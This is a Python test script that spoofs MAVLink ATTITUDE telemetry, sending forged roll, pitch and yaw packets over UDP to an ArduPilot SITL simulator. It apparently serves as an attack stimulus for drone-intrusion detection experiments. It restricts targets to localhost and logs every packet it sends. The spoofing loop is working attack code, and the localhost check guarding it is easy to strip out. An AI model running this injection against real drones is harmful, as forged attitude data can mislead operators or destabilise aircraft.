"""
attitude_spoof_sim.py -- SIMULATOR-ONLY MAVLink ATTITUDE injection stimulus
for DVD / ArduPilot SITL testing.

Refuses to run against anything that isn't localhost. Logs every packet sent
with a run ID and saves run metadata for collect_run.py / evaluate.py.

Usage:
  python attitude_spoof_sim.py --target 127.0.0.1:14551 --duration-s 30 \
      --rate-hz 5 --sim-confirm
"""
import argparse
import json
import os
import socket
import sys
import time

from pymavlink import mavutil

from aero_common import new_run_id, save_run_meta

ALLOWED_HOSTS = {"127.0.0.1", "::1", "localhost"}


def assert_sim_target(ip_str: str):
    if ip_str not in ALLOWED_HOSTS:
        sys.exit(
            f"REFUSED: target '{ip_str}' is not localhost. "
            f"This script only injects into a local SITL instance."
        )


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="ip:port, must be localhost")
    ap.add_argument("--duration-s", type=float, required=True)
    ap.add_argument("--rate-hz", type=float, default=5.0)
    ap.add_argument("--roll", type=float, default=0.9)
    ap.add_argument("--pitch", type=float, default=-0.9)
    ap.add_argument("--yaw", type=float, default=3.0)
    ap.add_argument("--log", default="data/stimulus_log.jsonl")
    ap.add_argument("--data-dir", default="data")
    ap.add_argument(
        "--sim-confirm",
        action="store_true",
        help="Required acknowledgment that this targets SITL only",
    )
    args = ap.parse_args()

    if not args.sim_confirm:
        sys.exit("REFUSED: pass --sim-confirm to acknowledge this is simulator-only.")

    ip_str, port_str = args.target.split(":")
    assert_sim_target(ip_str)
    port = int(port_str)

    run_id = new_run_id()
    os.makedirs(os.path.dirname(args.log) or ".", exist_ok=True)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    mav = mavutil.mavlink.MAVLink(None)
    mav.srcSystem, mav.srcComponent = 1, 1

    period = 1.0 / args.rate_hz
    start_time = time.time()
    t_end = start_time + args.duration_s
    sent = 0

    print(f"[attitude_spoof_sim] RUN_ID={run_id}")
    print(
        f"[attitude_spoof_sim] spoofing ATTITUDE to {ip_str}:{port} "
        f"for {args.duration_s}s at {args.rate_hz} Hz "
        f"(roll={args.roll}, pitch={args.pitch}, yaw={args.yaw})"
    )

    with open(args.log, "a") as logf:
        while time.time() < t_end:
            t0 = time.time()
            att = mav.attitude_encode(
                time_boot_ms=int(t0 * 1000) % 4294967295,
                roll=args.roll,
                pitch=args.pitch,
                yaw=args.yaw,
                rollspeed=0.0,
                pitchspeed=0.0,
                yawspeed=0.0,
            ).pack(mav)
            sock.sendto(att, (ip_str, port))
            sent += 1
            logf.write(
                json.dumps(
                    {
                        "run_id": run_id,
                        "host_time": t0,
                        "event": "attitude_sent",
                        "seq": sent,
                        "roll": args.roll,
                        "pitch": args.pitch,
                        "yaw": args.yaw,
                    }
                )
                + "\n"
            )
            time.sleep(max(0, period - (time.time() - t0)))

    end_time = time.time()
    save_run_meta(
        run_id,
        kind="stimulus",
        start_time=start_time,
        end_time=end_time,
        params={
            "target": args.target,
            "duration_s": args.duration_s,
            "rate_hz": args.rate_hz,
            "roll": args.roll,
            "pitch": args.pitch,
            "yaw": args.yaw,
        },
        data_dir=args.data_dir,
    )

    print(f"[attitude_spoof_sim] done. sent={sent}. RUN_ID={run_id}")
    print(
        "[attitude_spoof_sim] Confirm effect independently via MAVProxy/detector/.BIN -- "
        "do not trust send success alone."
    )


if __name__ == "__main__":
    main()
